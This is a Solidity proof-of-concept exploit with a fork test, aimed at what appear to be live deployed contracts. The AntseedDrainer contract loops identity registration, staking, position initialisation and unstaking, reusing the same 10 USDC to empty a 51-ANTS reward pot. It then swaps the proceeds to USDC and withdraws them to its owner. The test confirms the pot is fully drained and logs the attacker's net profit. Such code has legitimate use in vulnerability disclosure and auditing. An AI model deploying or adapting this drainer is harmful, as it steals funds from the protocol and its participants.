// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function prank(address) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IERC8004 {
    function register(string calldata agentURI) external returns (uint256);
    function ownerOf(uint256) external view returns (address);
}
interface IStaking {
    function stake(uint256 agentId, uint256 amount) external;
    function unstake() external;
    function getAgentId(address) external view returns (uint256);
    function isStakedAboveMin(address) external view returns (bool);
    function slashing() external view returns (address);
}
interface IPositionInit {
    function initPosition() external returns (uint256);
    function remainingInits() external view returns (uint256);
    function initAmount() external view returns (uint256);
    function initEndEpoch() external view returns (uint64);
}
interface ISellerPools {
    function positions(uint256) external view returns (address owner, uint256 agentId, uint256 amount, uint256 weightAmount, uint64 stakeStartEpoch, uint64 stakeEndEpoch, uint64 closedAtEpoch, bool withdrawn);
    function withdrawStake(uint256) external;
    function currentEpoch() external view returns (uint256);
    function maxSlashBps() external view returns (uint256);
}
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

contract AntseedDrainer {
    address public immutable owner;
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 constant ANTS = IERC20(0xa87EE81b2C0Bc659307ca2D9ffdC38514DD85263);
    IERC8004 constant IDENTITY = IERC8004(0x8004A169FB4a3325136EB29fA0ceB6D2e539a432);
    IStaking constant LEGACY_STAKING = IStaking(0x3652E6B22919bd322A25723B94BB207602E5c8e6);
    IPositionInit constant POSITION_INIT = IPositionInit(0xB68AD13b681319fcEB6b0A640c2fd96C0138CBc8);
    ISellerPools constant SELLER_POOLS = ISellerPools(0x8Bf4d39AA13F3CB03F87D9500767fBc4D0940652);
    ISwapRouter02 constant ROUTER = ISwapRouter02(0x2626664c2603336E57B271c5C0b26F421741e481);
    uint256 constant STAKE = 10_000_000; // 10 USDC

    constructor() {
        owner = msg.sender;
        USDC.approve(address(LEGACY_STAKING), type(uint256).max);
        ANTS.approve(address(ROUTER), type(uint256).max);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    function attackBatch(uint256 n) external {
        require(msg.sender == owner, "owner");
        require(USDC.balanceOf(address(this)) >= STAKE, "need 10 USDC working capital");
        for (uint256 i = 0; i < n; i++) {
            uint256 agentId = IDENTITY.register("ipfs://antseed-poc");
            require(IDENTITY.ownerOf(agentId) == address(this), "agent owner");
            LEGACY_STAKING.stake(agentId, STAKE);
            require(LEGACY_STAKING.isStakedAboveMin(address(this)), "min stake");
            require(LEGACY_STAKING.getAgentId(address(this)) == agentId, "agent binding");
            uint256 positionId = POSITION_INIT.initPosition();
            (address posOwner, uint256 pAgentId, uint256 amount,,,,,) = SELLER_POOLS.positions(positionId);
            require(posOwner == address(this) && pAgentId == agentId && amount == 1e18, "bad position");
            LEGACY_STAKING.unstake();
            require(USDC.balanceOf(address(this)) >= STAKE, "stake not recycled");
            SELLER_POOLS.withdrawStake(positionId);
        }
    }

    function sellAnts(uint256 minUsdcOut) external returns (uint256 out) {
        require(msg.sender == owner, "owner");
        uint256 bal = ANTS.balanceOf(address(this));
        require(bal > 0, "no ANTS");
        out = ROUTER.exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: address(ANTS),
                tokenOut: address(USDC),
                fee: 10000,
                recipient: address(this),
                amountIn: bal,
                amountOutMinimum: minUsdcOut,
                sqrtPriceLimitX96: 0
            })
        );
    }

    function withdrawAll(address to) external {
        require(msg.sender == owner, "owner");
        USDC.transfer(to, USDC.balanceOf(address(this)));
        uint256 antsBal = ANTS.balanceOf(address(this));
        if (antsBal > 0) ANTS.transfer(to, antsBal);
    }
}

contract AntseedLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 constant ANTS = IERC20(0xa87EE81b2C0Bc659307ca2D9ffdC38514DD85263);
    address constant DEPOSITS = 0x0F7a3a8f4Da01637d1202bb5443fcF7F88F99fD2;
    address constant POSITION_INIT = 0xB68AD13b681319fcEB6b0A640c2fd96C0138CBc8;
    address constant LEGACY_STAKING = 0x3652E6B22919bd322A25723B94BB207602E5c8e6;
    address constant SELLER_POOLS = 0x8Bf4d39AA13F3CB03F87D9500767fBc4D0940652;
    address constant DEAD = 0x000000000000000000000000000000000000dEaD;
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function _preflight() internal view {
        require(ANTS.balanceOf(POSITION_INIT) == 51e18, "pot != 51 ANTS");
        require(IPositionInit(POSITION_INIT).remainingInits() == 51, "remaining != 51");
        require(IPositionInit(POSITION_INIT).initEndEpoch() == 126, "end epoch changed");
        require(ISellerPools(SELLER_POOLS).currentEpoch() == 36, "epoch changed");
        require(IStaking(LEGACY_STAKING).slashing() == address(0), "slashing enabled");
    }

    function test_Smoke2Loops() public {
        _preflight();
        AntseedDrainer d = new AntseedDrainer();
        vm.prank(DEPOSITS);
        USDC.transfer(address(d), 10_000_000);
        d.attackBatch(2);
        require(ANTS.balanceOf(address(d)) == 1e18, "2 loops liquid != 1 ANTS");
        require(USDC.balanceOf(address(d)) == 10_000_000, "USDC not recycled");
        emit log_named_uint("smoke_liquid_ants", ANTS.balanceOf(address(d)));
    }

    function test_FullDrain51_AndExitSwap() public {
        _preflight();
        uint256 potBefore = ANTS.balanceOf(POSITION_INIT);
        uint256 deadBefore = ANTS.balanceOf(DEAD);
        uint256 usdcBefore = USDC.balanceOf(DEPOSITS);
        AntseedDrainer d = new AntseedDrainer();
        vm.prank(DEPOSITS);
        USDC.transfer(address(d), 10_000_000);
        require(usdcBefore > 10_000_000, "deposits lacks USDC");
        uint256 startUsdc = USDC.balanceOf(address(d));
        uint256 g0 = gasleft();
        d.attackBatch(17);
        uint256 g1 = gasleft();
        d.attackBatch(17);
        uint256 g2 = gasleft();
        d.attackBatch(17);
        uint256 g3 = gasleft();
        emit log_named_uint("gas_batch1", g0 - g1);
        emit log_named_uint("gas_batch2", g1 - g2);
        emit log_named_uint("gas_batch3", g2 - g3);
        require(ANTS.balanceOf(POSITION_INIT) == 0, "pot not drained");
        require(potBefore - ANTS.balanceOf(POSITION_INIT) == 51e18, "pot delta");
        require(ANTS.balanceOf(address(d)) == 25.5e18, "liquid ANTS");
        require(ANTS.balanceOf(DEAD) - deadBefore == 25.5e18, "burned ANTS");
        require(USDC.balanceOf(address(d)) == startUsdc, "USDC not fully recycled");
        uint256 usdcOut = d.sellAnts(0);
        emit log_named_uint("ants_sold", 25.5e18);
        emit log_named_uint("usdc_out_from_swap", usdcOut);
        emit log_named_uint("usdc_balance_after_sale", USDC.balanceOf(address(d)));
        emit log_named_uint("attacker_net_usd_base_units_before_gas", USDC.balanceOf(address(d)) - startUsdc);
        require(usdcOut > 7_500_000, "exit liquidity too low");
        require(USDC.balanceOf(address(d)) == startUsdc + usdcOut, "usdc accounting");
        emit log_named_uint("block_number", block.number);
        emit log_named_uint("block_timestamp", block.timestamp);
        emit log_named_address("drainer", address(d));
    }
}
